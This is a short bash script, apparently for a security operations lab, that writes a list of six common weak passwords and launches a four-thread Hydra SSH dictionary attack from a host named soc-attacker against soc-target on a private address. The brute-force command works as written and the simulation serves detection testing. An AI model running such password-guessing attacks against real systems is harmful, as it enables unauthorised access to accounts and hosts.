#!/usr/bin/env bash
# Controlled SSH brute-force simulation from soc-attacker (10.148.0.4) -> soc-target (10.148.0.3)
set -euo pipefail

TARGET_IP="10.148.0.3"
WORDLIST="passwords.txt"

cat << 'EOF' > "${WORDLIST}"
password
123456
admin123
letmein
summer2026
welcome1
EOF

echo "[*] Launching 4-thread Hydra SSH dictionary attack against ${TARGET_IP}..."
hydra -l invaliduser -P "${WORDLIST}" "ssh://${TARGET_IP}" -t 4